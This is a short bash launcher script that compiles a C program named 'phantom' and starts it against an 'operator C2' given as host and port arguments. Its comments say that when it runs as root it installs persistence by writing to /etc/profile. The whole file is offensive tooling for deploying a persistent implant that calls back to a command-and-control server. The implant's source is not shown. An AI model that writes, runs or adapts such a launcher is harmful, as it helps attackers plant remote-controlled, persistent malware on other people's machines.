#!/bin/bash
# compile_run.sh - build phantom and start it against the operator C2.
# Usage: ./compile_run.sh [LHOST] [LPORT]
set -e

LHOST="${1:-127.0.0.1}"
LPORT="${2:-4444}"

gcc -O2 -fPIC -o phantom phantom.c -ldl -pthread -lm

if [ "$(id -u)" -eq 0 ]; then
    ./phantom --install
else
    echo "[!] not root: skipping --install persistence (needs write access to /etc/profile)"
fi

exec ./phantom --server "$LHOST" --port "$LPORT"
